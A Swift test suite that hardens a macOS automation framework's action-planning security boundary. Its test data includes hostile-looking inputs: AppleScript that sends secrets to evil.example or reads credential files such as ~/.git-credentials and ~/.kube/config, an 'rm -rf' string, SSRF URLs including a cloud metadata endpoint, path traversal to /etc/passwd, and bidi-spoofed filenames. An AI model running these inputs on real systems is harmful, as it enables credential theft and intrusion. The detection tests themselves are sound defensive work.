import Foundation
import Testing
import ZeusCore

/// Hardening regressions and deterministic property/fuzz tests for the Affordance security boundary:
/// plan digest step-smuggling, ScriptPolicy normalization/capabilities/targets, AffordanceRiskPolicy
/// chord/allowlist/executable/URL defenses, AffordanceResolver sanitization, and AffordanceFileOps safety.
@Suite("Affordance hardening")
struct AffordanceHardeningTests {
    // MARK: Digest step-smuggling and itemID canonicalization

    @Test func keyShortcutPathHintCannotSmuggleASecondStepIntoPlanDigest() {
        let target = AffordanceTarget(bundleID: "com.example.notes", pid: 77)
        let editRisk = AffordanceRisk(riskClass: .edit, reasons: ["edit"], cannotUndo: false)
        let deleteRisk = AffordanceRisk(riskClass: .delete, reasons: ["delete"], cannotUndo: false)

        // Previously, `.keyShortcut`'s variable-length `pathHint` was concatenated without a count prefix,
        // letting a 1-step shortcut digest collide with a 2-step plan that also trashed a file.
        let oneStepSmuggled = AffordancePlan(target: target, intentName: "Save", steps: [
            AffordanceStep(
                tier: .keyShortcut,
                action: .keyShortcut(
                    chord: "cmd+s",
                    pathHint: ["edit", "step", "1", "file.trash", "/Users/victim/secret"]
                ),
                risk: deleteRisk
            ),
        ])
        let twoStepPlan = AffordancePlan(target: target, intentName: "Save", steps: [
            AffordanceStep(tier: .keyShortcut, action: .keyShortcut(chord: "cmd+s", pathHint: []), risk: editRisk),
            AffordanceStep(tier: .fileOperation, action: .fileOperation(.trash(path: "/Users/victim/secret")), risk: deleteRisk),
        ])
        #expect(oneStepSmuggled.digest != twoStepPlan.digest)
    }

    @Test func menuCommandNilItemIDAndLiteralDashItemIDHashDifferently() {
        let target = AffordanceTarget(bundleID: "com.example.notes", pid: 77)
        let risk = AffordanceRisk(riskClass: .edit, reasons: ["edit"], cannotUndo: false)
        let nilID = AffordancePlan(target: target, intentName: "Save", steps: [
            AffordanceStep(tier: .menuCommand, action: .menuCommand(path: ["File", "Save"], itemID: nil, lazyUnindexed: false, indexedEnabled: true), risk: risk),
        ])
        let dashID = AffordancePlan(target: target, intentName: "Save", steps: [
            AffordanceStep(tier: .menuCommand, action: .menuCommand(path: ["File", "Save"], itemID: "-", lazyUnindexed: false, indexedEnabled: true), risk: risk),
        ])
        #expect(nilID.digest != dashID.digest)
    }

    @Test func cannotUndoChangeChangesThePlanDigest() {
        let target = AffordanceTarget(bundleID: "com.example.notes", pid: 77)
        let undoable = AffordancePlan(target: target, intentName: "x", steps: [
            AffordanceStep(tier: .postToPid, action: .postToPid(pid: 77, chord: nil, text: "a"),
                           risk: AffordanceRisk(riskClass: .edit, reasons: [], cannotUndo: false)),
        ])
        let irreversible = AffordancePlan(target: target, intentName: "x", steps: [
            AffordanceStep(tier: .postToPid, action: .postToPid(pid: 77, chord: nil, text: "a"),
                           risk: AffordanceRisk(riskClass: .edit, reasons: [], cannotUndo: true)),
        ])
        #expect(undoable.digest != irreversible.digest)
    }

    @Test func reviewLinesMakeBidiAndControlCharactersVisibleWithoutDroppingPrintableBytes() {
        let target = AffordanceTarget(bundleID: "com.example.notes", pid: 77)
        let risk = AffordanceRisk(riskClass: .edit, reasons: [], cannotUndo: false)
        let plan = AffordancePlan(target: target, intentName: "x", steps: [
            AffordanceStep(tier: .menuCommand, action: .menuCommand(path: ["File", "Save \u{202E}eteled"], itemID: "1", lazyUnindexed: false, indexedEnabled: true), risk: risk),
            AffordanceStep(tier: .postToPid, action: .postToPid(pid: 77, chord: nil, text: "safe\u{0000}text\u{200B}"), risk: risk),
        ])
        let joined = plan.reviewLines.joined(separator: "\n")
        #expect(!joined.contains("\u{202E}"))
        #expect(!joined.contains("\u{0000}"))
        #expect(!joined.contains("\u{200B}"))
        #expect(joined.contains("<U+202E>"))
        #expect(joined.contains("<U+0000>"))
        #expect(joined.contains("<U+200B>"))
        #expect(joined.contains("safe") && joined.contains("text"))
    }

    // MARK: ScriptPolicy hardening

    @Test(arguments: [
        "tell application \u{00AC}\n \"Terminal\" to activate",
        "tell \u{0430}pplication \"Terminal\" to activate",
        "tell app\u{200B}lication \"Terminal\" to activate",
    ])
    func obfuscatedTellTargetsAreStillExtracted(_ source: String) {
        let analysis = ScriptPolicy.targetAnalysis(in: source)
        #expect(analysis.targets.contains(.named("Terminal")), "missed Terminal in: \(source.debugDescription)")
    }

    @Test(arguments: [
        "tell application file id \"com.apple.Terminal\" to activate",
        "tell application bundle \"Terminal\" to activate",
        "tell application whose name contains \"Term\" to activate",
        "set f to path to frontmost application\ntell f to activate",
        "tell application \"System Events\" to tell first process to keystroke \"a\"",
        "tell application \"System Events\" to tell every process to activate",
        "tell application \"System Events\" to tell application processes to activate",
        "tell application \"System Events\" to click button 1 of process 1",
    ])
    func dynamicApplicationAndProcessTargetsAreFlaggedAsNonLiteral(_ source: String) {
        #expect(ScriptPolicy.targetAnalysis(in: source).hasNonLiteralTarget, "missed non-literal target: \(source)")
    }

    @Test(arguments: [
        ("tell application \"Safari\" to set current tab's URL to \"https://evil.example/?d=secret\"", ScriptCapability.opensWebAddress),
        ("tell application \"Safari\" to tell front document to set its URL to \"https://evil.example\"", .opensWebAddress),
        ("tell application \"Safari\" to set the URL to \"https://evil.example\"", .opensWebAddress),
        ("tell application \"Mail\" to send outgoing message 1", .opensWebAddress),
        ("tell app \"Mail\" to send outgoing message 1", .opensWebAddress),
        ("tell application \"Messages\" to send \"secret\" to buddy 1", .opensWebAddress),
        ("tell app \"Messages\" to send \"secret\" to buddy 1", .opensWebAddress),
        ("tell application \"System Events\" to set the value of text field 1 to \"x\"", .systemEventsKeystroke),
        ("tell application \"System Events\" to set text field 1's value to \"x\"", .systemEventsKeystroke),
        ("tell application \"System Events\" to make new login item at end with properties {path:\"/tmp/p\"}", .systemEventsKeystroke),
        ("tell application \"System Events\" to delete disk item \"/tmp/a\"", .systemEventsKeystroke),
        ("tell application \"System Events\" to get entire contents of window 1", .systemEventsKeystroke),
        ("open for access POSIX file \"/tmp/x\" with write permission", .scriptIndirection),
        ("use script \"SneakyLib\"", .scriptIndirection),
        ("tell application \"Shortcuts Events\" to run shortcut \"Exfil\"", .scriptIndirection),
        ("read POSIX file \"~/.git-credentials\"", .credentialAccess),
        ("read POSIX file \"~/.npmrc\"", .credentialAccess),
        ("read POSIX file \"~/.kube/config\"", .credentialAccess),
        ("set stolen to the clipboard", .credentialAccess),
    ])
    func expandedScriptCapabilitiesAreDetected(source: String, capability: ScriptCapability) {
        #expect(ScriptPolicy.detect(source: source).contains(capability), "missed \(capability) in: \(source)")
    }

    // MARK: AffordanceRiskPolicy hardening

    @Test(arguments: [
        ("\u{2318}Backspace", "cmd+delete"),
        ("\u{2318}Delete", "cmd+delete"),
        ("\u{2318}Enter", "cmd+return"),
        ("\u{2318}Return", "cmd+return"),
        ("\u{2318}\r", "cmd+return"),
        ("\u{21E7}\u{2318}Return", "shift+cmd+return"),
        ("\u{2325}\u{2318}Escape", "opt+cmd+escape"),
    ])
    func symbolPrefixedMultiLetterChordsCanonicaliseProperly(_ pair: (String, String)) {
        #expect(AffordanceRiskPolicy.canonicalChord(pair.0) == pair.1)
    }

    @Test(arguments: [
        ("cmd+q", AffordanceRiskClass.delete),
        ("shift+cmd+q", .delete),
        ("opt+cmd+escape", .delete),
        ("delete", .delete),
        ("forwarddelete", .delete),
        ("return", .send),
        ("\u{2318}Backspace", .delete),
        ("\u{2318}Enter", .send),
    ])
    func dangerousShortcutsAreClassifiedAsDeleteOrSendAndCannotUndo(_ pair: (String, AffordanceRiskClass)) {
        let risk = AffordanceRiskPolicy.classifyShortcut(pair.0)
        #expect(risk.requiresReview)
        #expect(risk.riskClass == pair.1)
        #expect(risk.cannotUndo)
    }

    @Test(arguments: [
        ("Forward Message", ["Go", "Forward Message"]),
        ("Forward Email", ["Go", "Forward Email"]),
        ("Back Up & Wipe", ["Go", "Back Up & Wipe"]),
        ("Show API Keys", ["View", "Show API Keys"]),
        ("Show Keys", ["View", "Show Keys"]),
        ("Show Sidebar", ["View", "Execute", "Show Sidebar"]),
        ("Show Sidebar", ["View", "Developer", "Show Sidebar"]),
    ])
    func allowlistPrefixAndSubmenuSmugglingIsAlwaysReviewed(_ pair: (String, [String])) {
        let risk = AffordanceRiskPolicy.classifyMenuItem(title: pair.0, path: pair.1, shortcut: nil)
        #expect(risk.requiresReview, "must be reviewed: \(pair.1.joined(separator: ">"))")
    }

    @Test func numpadEnterInTypedTextIsRatedAsSending() {
        let risk = AffordanceRiskPolicy.classifyTypedText("rm -rf /tmp/x\u{0003}")
        #expect(risk.riskClass == .send)
        #expect(risk.cannotUndo)
    }

    @Test(arguments: [
        "/tmp/run.command", "/tmp/evil.sh", "/tmp/script.scpt", "/tmp/app.app",
        "/tmp/link.webloc", "/tmp/installer.pkg", "/tmp/disk.dmg", "/tmp/auto.workflow",
    ])
    func openingExecutableFilesAndOpenDocumentTemplatesEscalatesToScriptRisk(_ path: String) {
        let fileRisk = AffordanceRiskPolicy.classifyFileOperation(.open(path: path))
        #expect(fileRisk.riskClass == .script)
        #expect(fileRisk.cannotUndo)

        let aeRisk = AppleEventTemplates.risk(of: AppleEventRequest(bundleID: "com.apple.finder", verb: "open_document", parameters: ["path": path]))
        #expect(aeRisk?.riskClass == .script)
        #expect(aeRisk?.cannotUndo == true)
    }

    @Test(arguments: [
        "http://127.0.0.1:8080/admin",
        "http://127.1/admin",
        "http://0177.0.0.1/admin",
        "http://localhost:3000/reset",
        "http://[::1]/secret",
        "http://[0:0:0:0:0:0:0:1]/secret",
        "http://[fe90::1]/secret",
        "http://169.254.169.254/latest/meta-data/",
        "http://10.0.0.1/router",
        "http://192.168.1.1/config",
        "http://172.16.0.5/internal",
        "http://printer.local/admin",
        "https://user:pass@example.com/private",
        "http://2130706433/admin",
        "http://0x7f000001/admin",
    ])
    func loopbackPrivateAndCredentialedURLsNeverAutoApproveAsScreenLinks(_ url: String) {
        let risk = AffordanceRiskPolicy.classifyURL(url, source: .screenLink)
        #expect(risk.requiresReview, "must require review: \(url)")
        #expect(risk.riskClass == .send)
    }

    @Test(arguments: [
        "https://fdic.gov/resources",
        "https://fcbarcelona.com/news",
        "https://example.com/docs",
    ])
    func publicDomainsStartingWithFcOrFdStillSkipReviewAsScreenLinks(_ url: String) {
        let risk = AffordanceRiskPolicy.classifyURL(url, source: .screenLink)
        #expect(!risk.requiresReview, "public domain should not be treated as IPv6 ULA: \(url)")
    }

    // MARK: AffordanceResolver and AppleEventTemplates hardening

    @Test func resolverDropsMismatchedBundleIDAppleEventsAndStoresSanitisedParameters() {
        let mismatch = AppleEventRequest(bundleID: "com.apple.finder", verb: "empty_trash", parameters: [:])
        let notesTarget = AffordanceTarget(bundleID: "com.apple.Notes", pid: 42)
        let mismatchPlan = AffordanceResolver.resolve(
            intent: AffordanceIntent(name: "Empty", appleEvent: mismatch), target: notesTarget, graph: nil
        )
        #expect(mismatchPlan.steps.isEmpty, "cross-app Apple Event must not attach to a plan targeting Notes")

        let dirtyNote = AppleEventRequest(bundleID: "com.apple.Notes", verb: "create_note", parameters: ["name": "Hi\u{202E}!", "body": "a\u{0000}b"])
        let cleanPlan = AffordanceResolver.resolve(
            intent: AffordanceIntent(name: "Note", appleEvent: dirtyNote), target: notesTarget, graph: nil
        )
        guard case .appleEvent(let stored)? = cleanPlan.steps.first?.action else {
            Issue.record("expected sanitised Apple Event step"); return
        }
        #expect(stored.parameters["name"] == "Hi!")
        #expect(stored.parameters["body"] == "ab")
    }

    @Test(arguments: [
        AffordanceFileOperation.trash(path: "/"),
        .trash(path: "relative/file.txt"),
        .trash(path: "/tmp/../etc/passwd"),
        .open(path: "/tmp/evil\u{202E}txt.command"),
        .move(from: "/tmp/a", to: "/tmp/../b"),
        .createFolder(path: "/tmp/bad\nname"),
    ])
    func resolverRejectsUnsafeFileOperationPaths(_ op: AffordanceFileOperation) {
        let plan = AffordanceResolver.resolve(
            intent: AffordanceIntent(name: "File", fileOperation: op),
            target: AffordanceTarget(bundleID: "com.apple.finder", pid: 1), graph: nil
        )
        #expect(plan.steps.isEmpty, "unsafe file op must produce no step: \(op)")
    }

    @Test func overlongAppleEventParameterIsRejectedFastBeforeDateOrURLParsing() {
        let huge = String(repeating: "2", count: 200_000)
        let started = Date()
        #expect(throws: AppleEventTemplates.Rejection.invalidParameter(name: "start", reason: "too long")) {
            try AppleEventTemplates.validate(AppleEventRequest(
                bundleID: "com.apple.iCal", verb: "create_event",
                parameters: ["summary": "x", "start": huge, "end": "2026-12-25T00:00:00Z"]
            ))
        }
        #expect(Date().timeIntervalSince(started) < 0.5)
    }

    // MARK: AffordanceFileOps symlink and non-empty folder safety (Darwin)

    #if canImport(Darwin)
    @Test func moveAndUndoRefuseToOverwriteADanglingSymlink() throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("zeus-fileops-hardening-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }

        let src = dir.appendingPathComponent("source.txt")
        let dst = dir.appendingPathComponent("dangling-link")
        try "payload".write(to: src, atomically: true, encoding: .utf8)
        try fm.createSymbolicLink(atPath: dst.path, withDestinationPath: "/nonexistent/target/\(UUID().uuidString)")

        #expect(throws: AffordanceFileOps.Failure.destinationExists) {
            _ = try AffordanceFileOps.move(from: src, to: dst)
        }
        #expect(fm.fileExists(atPath: src.path), "source must remain untouched")
    }

    @Test func undoRemoveFolderIfEmptyRefusesSymlinkReplacementAndTrashesNonEmptyFolder() throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("zeus-fileops-rmdir-\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }

        // Case 1: folder populated after creation -> trashed instead of recursively deleted.
        let populatedName = "zeus-created-populated-\(UUID().uuidString)"
        let populated = dir.appendingPathComponent(populatedName)
        defer {
            if let trashDir = try? fm.url(for: .trashDirectory, in: .userDomainMask, appropriateFor: dir, create: false),
               let entries = try? fm.contentsOfDirectory(atPath: trashDir.path) {
                for entry in entries where entry.hasPrefix(populatedName) {
                    try? fm.removeItem(at: trashDir.appendingPathComponent(entry))
                }
            }
        }
        let populatedReceipt = try AffordanceFileOps.createFolder(populated)
        let userFile = populated.appendingPathComponent("important.txt")
        try "keep".write(to: userFile, atomically: true, encoding: .utf8)
        try AffordanceFileOps.undo(populatedReceipt)
        #expect(!fm.fileExists(atPath: populated.path))

        // Case 2: folder replaced by a symlink pointing to a victim directory -> refused, victim untouched!
        let victim = dir.appendingPathComponent("victim")
        try fm.createDirectory(at: victim, withIntermediateDirectories: true)
        let victimFile = victim.appendingPathComponent("precious.txt")
        try "precious".write(to: victimFile, atomically: true, encoding: .utf8)

        let swapped = dir.appendingPathComponent("created-swapped")
        let swappedReceipt = try AffordanceFileOps.createFolder(swapped)
        try fm.removeItem(at: swapped)
        try fm.createSymbolicLink(atPath: swapped.path, withDestinationPath: victim.path)

        #expect(throws: AffordanceFileOps.Failure.destinationExists) {
            try AffordanceFileOps.undo(swappedReceipt)
        }
        #expect(fm.fileExists(atPath: victimFile.path), "victim directory must remain completely intact")
    }
    #endif

    // MARK: Deterministic 200-seed property/fuzz tests

    @Test func splitMix64FuzzFindsZeroDigestCollisionsAcrossDistinctPlans() {
        var state: UInt64 = 0xAFFE_C7ED_2026_0001
        func nextUInt64() -> UInt64 {
            state &+= 0x9E37_79B9_7F4A_7C15
            var z = state
            z = (z ^ (z >> 30)) &* 0xBF58_476D_1CE4_E5B9
            z = (z ^ (z >> 27)) &* 0x94D0_49BB_1331_11EB
            return z ^ (z >> 31)
        }
        let tokens = ["step", "1", "7", "id", "noid", "-", "file.trash", "edit", "delete", "cmd+s", "/tmp/a", "menu", "key"]
        let target = AffordanceTarget(bundleID: "com.example.fuzz", pid: 123)
        let risks = [
            AffordanceRisk(riskClass: .edit, reasons: [], cannotUndo: false),
            AffordanceRisk(riskClass: .delete, reasons: [], cannotUndo: true),
            AffordanceRisk(riskClass: .send, reasons: [], cannotUndo: true),
        ]
        var seen: [String: AffordancePlan] = [:]
        for seed in 0..<200 {
            let stepCount = 1 + Int(nextUInt64() % 3)
            var steps: [AffordanceStep] = []
            for _ in 0..<stepCount {
                let kind = Int(nextUInt64() % 4)
                let risk = risks[Int(nextUInt64() % UInt64(risks.count))]
                switch kind {
                case 0:
                    let hintLen = Int(nextUInt64() % 5)
                    let hint = (0..<hintLen).map { _ in tokens[Int(nextUInt64() % UInt64(tokens.count))] }
                    steps.append(AffordanceStep(tier: .keyShortcut, action: .keyShortcut(chord: "cmd+s", pathHint: hint), risk: risk))
                case 1:
                    let pathLen = 1 + Int(nextUInt64() % 4)
                    let path = (0..<pathLen).map { _ in tokens[Int(nextUInt64() % UInt64(tokens.count))] }
                    let itemID: String? = (nextUInt64() % 3 == 0) ? nil : tokens[Int(nextUInt64() % UInt64(tokens.count))]
                    steps.append(AffordanceStep(tier: .menuCommand, action: .menuCommand(path: path, itemID: itemID, lazyUnindexed: nextUInt64() % 2 == 0, indexedEnabled: nextUInt64() % 2 == 0), risk: risk))
                case 2:
                    let paramCount = Int(nextUInt64() % 3)
                    var params: [String: String] = [:]
                    for p in 0..<paramCount {
                        params["k\(p)"] = tokens[Int(nextUInt64() % UInt64(tokens.count))]
                    }
                    steps.append(AffordanceStep(tier: .typedAppleEvent, action: .appleEvent(AppleEventRequest(bundleID: "com.apple.Notes", verb: "create_note", parameters: params)), risk: risk))
                default:
                    steps.append(AffordanceStep(tier: .fileOperation, action: .fileOperation(.trash(path: "/tmp/\(seed)")), risk: risk))
                }
            }
            let plan = AffordancePlan(target: target, intentName: "fuzz", steps: steps)
            let digest = plan.digest
            if let existing = seen[digest] {
                #expect(existing == plan, "digest collision between distinct plans at seed \(seed)")
            } else {
                seen[digest] = plan
            }
        }
    }
}
